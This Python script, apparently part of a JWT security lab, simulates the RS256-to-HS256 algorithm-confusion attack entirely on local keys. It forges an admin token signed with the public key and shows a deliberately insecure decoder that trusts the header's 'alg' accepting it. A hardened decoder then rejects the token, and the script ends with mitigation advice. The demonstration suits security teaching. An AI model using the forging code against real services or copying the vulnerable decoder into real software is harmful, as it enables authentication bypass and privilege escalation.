# =============================================================================
#  jwt-security-lab  —  Exploit: Algorithm Confusion  RS256 -> HS256  (VULN-01)
#  Author : Karim Deghidy
#
#  JWT libraries that derive the verification algorithm from the token header
#  are vulnerable to a key-confusion attack.  When a server is configured for
#  RS256 (asymmetric — verified with the PUBLIC key), an attacker can:
#
#    1. Obtain the server's public key — it is, by definition, public.
#    2. Craft a new token with the header field set to HS256.
#    3. Sign it using the public key as the HMAC-SHA256 secret.
#    4. Submit it to a vulnerable decoder that reads 'alg' from the header,
#       switches to symmetric verification, and uses the *same* public key
#       as the HMAC secret — producing a valid signature match.
#
#  This script performs a full end-to-end local simulation:
#    - RSA-2048 key pair generation (stand-in for the server's real keys)
#    - Legitimate RS256 token issuance and verification
#    - Forged HS256 token construction (public key as HMAC secret)
#    - Vulnerable decoder acceptance demonstration
#    - Hardened decoder rejection demonstration
#
#  Mapped to: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
#             OWASP API2:2023 — Broken Authentication
#
#  Usage: python attacks/alg_confusion.py
#         (No running server required — fully self-contained simulation)
# =============================================================================

import jwt
import json
import base64
import datetime
import hmac as _hmac_mod
import hashlib as _hashlib_mod
import calendar

try:
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.backends import default_backend
except ImportError:
    print("[!] Dependency missing.  Run: pip install cryptography")
    exit(1)

SEPARATOR = "─" * 60


# =============================================================================
#  Helpers
# =============================================================================

def generate_rsa_keypair(key_size: int = 2048):
    """
    Generate an RSA key pair simulating a server's long-term signing keys.
    key_size=2048 meets current NIST SP 800-57 recommendations.
    """
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=key_size,
        backend=default_backend(),
    )
    private_pem = private_key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.TraditionalOpenSSL,
        encryption_algorithm=serialization.NoEncryption(),
    )
    public_pem = private_key.public_key().public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    return private_pem, public_pem


def b64url(data) -> str:
    """URL-safe base64 encoding with no padding (RFC 4648 §5)."""
    if isinstance(data, dict):
        data = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def vulnerable_decode(token: str, public_key_pem: bytes) -> dict:
    """
    Simulates a vulnerable JWT decoder that reads 'alg' from the token header
    and applies it without whitelisting.

    When the attacker-controlled header specifies HS256, the decoder switches
    to symmetric verification and uses the available key material — the public
    key — as the HMAC secret.  The attacker's forged token passes because they
    signed it with that same public key.

    Note: modern PyJWT enforces key-type constraints and will refuse to use a
    PEM key object as an HMAC secret.  The simulation therefore performs raw
    HMAC verification to reproduce what a naive or older implementation does.
    """
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("Malformed token — expected three dot-separated segments")

    header_raw = parts[0] + "=" * (-len(parts[0]) % 4)
    header     = json.loads(base64.urlsafe_b64decode(header_raw))
    alg        = header.get("alg", "RS256")

    print(f"    [vulnerable decoder] Header claims alg='{alg}' — accepting without validation...")

    if alg == "HS256":
        # Key confusion: use the PUBLIC key bytes as the HMAC secret
        signing_input = f"{parts[0]}.{parts[1]}".encode()
        expected_sig  = _hmac_mod.new(public_key_pem, signing_input, _hashlib_mod.sha256).digest()
        actual_raw    = parts[2] + "=" * (-len(parts[2]) % 4)
        actual_sig    = base64.urlsafe_b64decode(actual_raw)

        if not _hmac_mod.compare_digest(expected_sig, actual_sig):
            raise jwt.InvalidSignatureError("HMAC signature mismatch")

        payload_raw = parts[1] + "=" * (-len(parts[1]) % 4)
        return json.loads(base64.urlsafe_b64decode(payload_raw))

    # Default RS256 path — uses the public key correctly
    return jwt.decode(token, public_key_pem, algorithms=["RS256"])


# =============================================================================
#  Main Simulation
# =============================================================================

def main():
    print(f"\n{'=' * 60}")
    print("  VULN-01  |  RS256->HS256 Algorithm Confusion  |  Karim Deghidy")
    print(f"{'=' * 60}")

    # ── Phase 1 : Key pair generation ────────────────────────────────────────
    print("\n[1] Generating RSA-2048 key pair (simulating server's signing keys)...")
    private_pem, public_pem = generate_rsa_keypair()
    print("    Private key : [RETAINED BY SERVER — never transmitted]")
    print("    Public key  : [DISTRIBUTED — endpoint, JWKS URI, or documentation]")
    print(f"\n    Public Key (PEM):\n{public_pem.decode()}")

    # ── Phase 2 : Legitimate token issuance ──────────────────────────────────
    print("[2] Server issues a legitimate RS256 token for user 'karim'...")
    now = datetime.datetime.now(datetime.timezone.utc)
    legitimate_payload = {
        "user": "karim",
        "role": "user",
        "iat" : now,
        "exp" : now + datetime.timedelta(hours=1),
    }
    legitimate_token = jwt.encode(legitimate_payload, private_pem, algorithm="RS256")
    print(f"    Token     : {legitimate_token[:70]}...")
    verified = jwt.decode(legitimate_token, public_pem, algorithms=["RS256"])
    print(f"    Verified  : {verified}")

    # ── Phase 3 : Attacker acquires public key ───────────────────────────────
    print("\n[3] Attacker retrieves the server's public key...")
    print("    Public keys are intentionally accessible — this is by design in PKI.")
    print("    Attacker now holds: public key + one intercepted token.\n")

    # ── Phase 4 : Forge HS256 token signed with public key ───────────────────
    print("[4] Constructing forged HS256 token — signing with public key as HMAC secret...")
    now_ts = int(calendar.timegm(now.timetuple()))
    forged_payload = {
        "user": "attacker",
        "role": "admin",
        "iat" : now_ts,
        "exp" : now_ts + 3600,
    }

    fh            = b64url({"alg": "HS256", "typ": "JWT"})
    fp            = b64url(forged_payload)
    signing_input = f"{fh}.{fp}".encode()
    sig           = _hmac_mod.new(public_pem, signing_input, _hashlib_mod.sha256).digest()
    forged_token  = f"{fh}.{fp}.{base64.urlsafe_b64encode(sig).rstrip(b'=').decode()}"

    print(f"    Forged token   : {forged_token[:70]}...")
    print(f"    Forged payload : {json.dumps(forged_payload, indent=4)}")

    # ── Phase 5 : Submit to vulnerable decoder ────────────────────────────────
    print("\n[5] Presenting forged token to VULNERABLE decoder...")
    try:
        result = vulnerable_decode(forged_token, public_pem)
        print(f"\n[!!!] EXPLOIT SUCCESSFUL — Vulnerable decoder accepted forged token")
        print(f"      Decoded payload:\n{json.dumps(result, indent=4)}")
        print(f"      Role asserted: {result.get('role')} — full admin access granted\n")
    except Exception as e:
        print(f"[-] Decoder rejected token: {e}")

    # ── Phase 6 : Confirm hardened decoder rejects it ─────────────────────────
    print("[6] Presenting same forged token to HARDENED decoder (algorithms=['RS256'])...")
    try:
        jwt.decode(forged_token, public_pem, algorithms=["RS256"])
        print("[!] Hardened decoder accepted — review whitelist configuration.")
    except Exception as e:
        print(f"[+] REJECTED — {type(e).__name__}")
        print("    Hardened decoder enforces RS256-only; HS256 header is discarded.\n")

    print(f"\n{SEPARATOR}")
    print("  Root Cause : 'alg' claim sourced from attacker-controlled token header.")
    print("  Mitigation : Enforce algorithm server-side — never read from the token:")
    print("               jwt.decode(token, public_key, algorithms=['RS256'])")
    print("               Never allow RS256 and HS256 on the same verification path.")
    print(SEPARATOR)


if __name__ == "__main__":
    main()